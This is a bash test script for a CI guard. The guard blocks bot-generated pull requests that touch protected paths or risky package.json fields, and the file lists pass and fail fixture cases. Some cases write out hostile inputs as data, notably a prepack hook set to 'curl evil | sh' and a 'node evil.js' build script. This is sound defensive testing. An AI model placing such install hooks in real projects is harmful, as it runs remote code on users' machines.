#!/usr/bin/env bash
# Fixture cases for regen-shape.sh, run by ci.yml on every PR. regen-shape
# itself only runs on fern-bot/ branches, so without this an edit to the
# matcher that fails open would go green.
set -euo pipefail

here="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
script="$here/regen-shape.sh"
repo_root="$(cd "$here/../.." && pwd)"

export GIT_AUTHOR_NAME=test GIT_AUTHOR_EMAIL=test@example.com
export GIT_COMMITTER_NAME=test GIT_COMMITTER_EMAIL=test@example.com
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1

work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT
mkdir "$work/repo"
log="$work/out.log"
cd "$work/repo"
git init -q -b main .

# Base: this repo's real .fernignore and package.json, plus a glob entry, a
# literal entry with glob characters and a negation.
cp "$repo_root/.fernignore" "$repo_root/package.json" .
printf '%s\n' 'src/custom/*.ts' 'src/[id].ts' '!src/negated.ts' >>.fernignore
mkdir -p src/custom scripts .github/workflows .fern
touch src/client.ts src/custom/a.ts 'src/[id].ts' src/negated.ts scripts/build.js \
  .github/workflows/ci.yml .fern/replay.lock README.md biome.json pnpm-lock.yaml justfile
git add -A
git commit -qm base
base="$(git rev-parse HEAD)"

failures=0
# expect <pass|fail> <check> <description> <mutation command...>
expect() {
  local want="$1" check="$2" desc="$3"
  shift 3
  git checkout -q -B case "$base"
  "$@"
  git add -A
  git commit -qm case --allow-empty
  local got=pass
  "$script" "$check" "$base" >"$log" 2>&1 || got=fail
  if [[ "$got" == "$want" ]]; then
    echo "ok   $check: $desc ($got)"
  else
    echo "FAIL $check: $desc (want $want, got $got)"
    sed 's/^/     /' "$log"
    failures=$((failures + 1))
  fi
}

append() { echo x >>"$1"; }
set_json() { jq "$1" package.json >p.tmp && mv p.tmp package.json; }

expect pass paths "generated source" append src/client.ts
expect pass paths "Fern Replay ledger" append .fern/replay.lock
expect pass paths "package.json (path check only)" set_json '.version="9.9.9-dev"'
expect pass paths "negated .fernignore entry" append src/negated.ts
expect fail paths ".github/ (directory entry)" append .github/workflows/ci.yml
expect fail paths "new file under .github/" touch .github/evil.yml
expect fail paths ".fernignore" append .fernignore
expect fail paths "pnpm-lock.yaml" append pnpm-lock.yaml
expect fail paths "scripts/" append scripts/build.js
expect fail paths "README.md (exact entry)" append README.md
expect fail paths "justfile deleted" git rm -q justfile
expect fail paths "biome.json renamed away" git mv biome.json biome2.json
expect fail paths "new .npmrc" touch .npmrc
expect fail paths "new .pnpmfile.cjs" touch .pnpmfile.cjs
expect fail paths "glob entry" append src/custom/a.ts
expect fail paths "literal entry with glob characters" append 'src/[id].ts'

expect pass package-json "unchanged" true
expect pass package-json "version, description, exports" \
  set_json '.version="9.9.9-dev" | .description="spec 9" | .exports["./new"]="./dist/cjs/new.js"'
expect fail package-json "prepack lifecycle hook" set_json '.scripts.prepack="curl evil | sh"'
expect fail package-json "build script" set_json '.scripts.build="node evil.js"'
expect fail package-json "files" set_json '.files += ["scripts"]'
expect fail package-json "dependencies" set_json '.dependencies.evil="1.0.0"'
expect fail package-json "devDependencies" set_json '.devDependencies.typescript="5.0.0"'
expect fail package-json "packageManager" set_json '.packageManager="pnpm@1.0.0"'
expect fail package-json "main entry point" set_json '.main="./evil.js"'
expect fail package-json "invalid JSON" sh -c 'echo "{" >package.json'

# A base without .fernignore must fail, not fall back to build_inputs alone.
git checkout -q -B nofernignore "$base"
git rm -q .fernignore
git commit -qm "no fernignore"
nobase="$(git rev-parse HEAD)"
append src/client.ts
git commit -qam change
if "$script" paths "$nobase" >"$log" 2>&1; then
  echo "FAIL paths: unreadable .fernignore at base (want fail, got pass)"
  failures=$((failures + 1))
else
  echo "ok   paths: unreadable .fernignore at base (fail)"
fi

if [[ "$failures" -ne 0 ]]; then
  echo "$failures case(s) failed"
  exit 1
fi
echo "All regen-shape cases passed."
